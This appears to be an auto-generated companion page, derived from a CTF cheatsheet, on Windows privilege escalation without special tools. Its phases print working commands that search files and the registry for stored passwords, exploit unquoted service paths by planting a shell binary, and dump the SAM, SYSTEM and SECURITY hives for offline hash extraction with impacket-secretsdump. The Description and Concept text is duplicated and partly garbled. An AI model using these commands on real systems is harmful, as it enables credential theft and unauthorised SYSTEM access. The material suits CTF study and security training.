# escalate privileges

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7E0B8489ACFE408A`
> Repository: thezakman/CTF-Heaven
> Original path: Cheatsheets/escalate_privileges.md
> Source: https://github.com/thezakman/CTF-Heaven/blob/c745137481e79cb59b193fe95865d50a70957975/Cheatsheets/escalate_privileges.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF Heaven
**Difficulty:** 

## Description

Need to escalate privileges without fancy tools? ==== 1) open CMD and type 2) Didn't work? Still need privilege escalation? 3) Steal SAM and cached credentials without fancy tools.

## Concept

Need to escalate privileges without fancy tools? ==== 1) open CMD and type 2) Didn't work? Still need privilege escalation? 3) Steal SAM and cached credentials without fancy tools.

## Objective

Reproduce the documented solution for escalate privileges and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

impacket

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
findstr /si password *.txt
findstr /si password *.xml
dir /s *pass* == *cred* == *vnc* == *.config*
findstr /spin "password" *.*
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
1) wmic service get name,displayname,pathname,startmode |findstr /i "auto" |findstr /i /v "c:\windows\\" |findstr /i /v """
2) Unquoted services that contain spaces = SYSTEM.

i.e. If binary is c:\Program Files\blah.exe. Place shell in c:\program.exe

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
1) reg save hklm\sam c:\SAM
reg save hklm\system c:\SYSTEM
reg save hklm\security c:\SECURITY

2) Copy to Linux host.

3) impacket-secretsdump -sam /root/SAM -security /root/SECURITY -system /root/SYSTEM LOCAL

## Source

- Repository: `thezakman/CTF-Heaven`
- Path: `Cheatsheets/escalate_privileges.md`
- Commit: `c745137481e79cb59b193fe95865d50a70957975`
- URL: https://github.com/thezakman/CTF-Heaven/blob/c745137481e79cb59b193fe95865d50a70957975/Cheatsheets/escalate_privileges.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
